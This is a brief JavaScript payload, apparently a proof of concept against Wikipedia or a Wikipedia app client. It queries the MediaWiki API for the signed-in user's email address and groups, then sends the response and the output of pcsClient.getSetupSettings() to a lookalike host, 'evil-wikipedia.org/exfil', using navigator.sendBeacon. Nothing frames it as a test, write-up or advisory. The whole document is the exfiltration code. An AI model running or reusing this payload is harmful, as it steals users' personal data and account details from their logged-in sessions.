fetch('https://en.wikipedia.org/w/api.php?action=query&meta=userinfo&uiprop=email|groups&format=json')
  .then(r => r.json())
  .then(data => {
    navigator.sendBeacon('https://evil-wikipedia.org/exfil', JSON.stringify(data));
  });

navigator.sendBeacon('https://evil-wikipedia.org/exfil', pcsClient.getSetupSettings());
